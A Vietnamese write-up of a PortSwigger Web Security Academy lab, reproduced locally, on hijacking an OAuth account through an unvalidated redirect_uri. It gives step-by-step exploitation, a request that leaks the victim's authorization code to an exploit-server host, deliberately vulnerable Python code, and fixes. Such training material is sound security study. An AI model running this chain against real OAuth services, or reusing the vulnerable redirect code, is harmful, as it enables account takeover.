# Lab: OAuth account hijacking via redirect_uri (Bản tiếng Việt)

> **PortSwigger Web Security Academy — PRACTITIONER** · tái hiện white-box (Python/aiohttp + Docker)
>
> **Mục tiêu:** dịch vụ OAuth không kiểm tra (validate) tham số chuyển hướng `redirect_uri`. Hãy làm rò rỉ mã ủy quyền (authorization code) của admin về exploit server của bạn, đưa nó vào callback của blog, rồi chiếm đoạt tài khoản (account hijacking) của admin. Xóa carlos.
>
> **Tài khoản:** social `wiener:peter`

Bản tái hiện white-box: một tiến trình đóng cả ba vai **blog** (`blog.lvh.me:4300`), **mạng xã hội** (`social.lvh.me:4300`) và **exploit server** (`exploit.lvh.me:4300`) kèm log truy cập (access log), được định tuyến theo header Host.

---

## 1. TL;DR — chạy ngay

```bash
docker compose up --build
```

| Trang | URL | Vai trò |
|---|---|---|
| Blog | http://blog.lvh.me:4300 | ứng dụng client + `/oauth-callback` |
| Mạng xã hội | http://social.lvh.me:4300 | nhà cung cấp OAuth (chấp nhận BẤT KỲ `redirect_uri` nào) |
| Exploit server | http://exploit.lvh.me:4300 | mục tiêu của khung nhúng (iframe), kèm log truy cập (access log) (`/log`) |

```bash
python tests/verify_redirect_uri.py   # chuỗi tấn công đầy đủ (Python thuần, không cần thư viện)
```

---

## 2. Thử thách

Endpoint cấp quyền (authorization endpoint) echo nguyên văn bất kỳ giá trị `redirect_uri` nào nó nhận được vào header `Location` của phản hồi `302` — không có whitelist, không có so khớp chính xác (exact-match). Ai kiểm soát được trình duyệt của nạn nhân (qua một iframe đặt trên exploit server) đều có thể hướng cú redirect mang mã về phía chính mình:

```
GET /auth?client_id=...&redirect_uri=http://exploit.lvh.me:4300/leak&response_type=code
→ 302 http://exploit.lvh.me:4300/leak?code=VICTIMS-CODE
```

Nạn nhân (đang có session social còn hiệu lực) không bao giờ thấy lời nhắc đăng nhập — mã ủy quyền (authorization code) được cấp một cách âm thầm và rơi thẳng vào log truy cập (access log) của kẻ tấn công. Kẻ tấn công sau đó đưa mã này tới `/oauth-callback` của blog và được đăng nhập vào với tư cách nạn nhân.

---

## 3. Giải từng bước (bám sát solution chính thức)

1. Đăng nhập bằng tài khoản social của bạn (`wiener:peter`) và khảo sát request `GET /auth?...` — để ý rằng bước chuyển hướng diễn ra tức thì (bạn đang có sẵn session social).
2. Gửi `/auth` tới Repeater; thử `redirect_uri=http://exploit...` — **không có lỗi**, giá trị bạn đưa vào xuất hiện trong header `Location`.
3. Đưa nạn nhân một iframe trỏ tới `/auth?...redirect_uri=http://exploit.../leak...`.
4. Đọc mã của nạn nhân từ log truy cập (access log) của exploit server.
5. Truy cập `http://blog.../oauth-callback?code=STOLEN-CODE` → được đăng nhập với tư cách admin.
6. Mở admin panel → xóa carlos.

Transcript thô ([evidence/raw-redirect-uri-transcript.txt](evidence/raw-redirect-uri-transcript.txt)).

---

## 4. White-box: code lỗ hổng trông thế nào

**Cú redirect không được kiểm tra (unvalidated redirect)** (`server.py` → `social_auth`):

```python
redirect_uri = request.query.get("redirect_uri", "")   # do kẻ tấn công kiểm soát
code = secrets.token_hex(16)
CODES[code] = user
return web.HTTPFound(f"{redirect_uri}?code={code}")      # ⚠ echo nguyên văn
```

**Callback cả tin** (`server.py` → `oauth_callback`): đổi bất kỳ mã hợp lệ nào lấy session của đúng user mà mã đó được cấp cho — kẻ tấn công không cần thông tin đăng nhập (credentials) của nạn nhân, chỉ cần chính mã mà trình duyệt của nạn nhân bị lừa giao nộp.

Luồng dữ liệu:

```
trình duyệt nạn nhân → iframe → GET /auth?redirect_uri=ATTACKER
   → 302 ATTACKER?code=VICTIM-CODE        (mã rò rỉ vào log của kẻ tấn công)
kẻ tấn công → GET /oauth-callback?code=VICTIM-CODE
   → session được tạo cho tài khoản của nạn nhân → admin panel → carlos bị xóa
```

---

## 5. Cách khắc phục

| Tầng | Lỗ hổng | Khắc phục |
|---|---|---|
| Endpoint cấp quyền (authorization) | `redirect_uri` không được kiểm tra | so khớp chính xác (exact-match) với whitelist đã đăng ký (không cho khớp một phần/wildcard) |
| Callback | tin tưởng bất kỳ mã hợp lệ nào | ràng buộc mã vào redirect_uri/client; chỉ dùng một lần (single-use); TTL ngắn |
| Session | cấp mã âm thầm với session còn hiệu lực | bắt buộc xác thực lại/tương tác khi cấp mã |
| Transport | mã nằm trong query string của URL | dùng luồng authorization-code + PKCE qua kênh back-end |

---

## 6. Checklist học tập

- [ ] Xác nhận `redirect_uri` chấp nhận giá trị tùy ý.
- [ ] Trước tiên hãy tự làm rò rỉ mã của chính mình về exploit server (tự kiểm thử).
- [ ] Đưa iframe tới nạn nhân và đọc mã của họ từ log.
- [ ] Hoàn tất luồng bằng mã bị đánh cắp và xóa carlos.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [OAuth account hijacking via redirect_uri](https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri).*
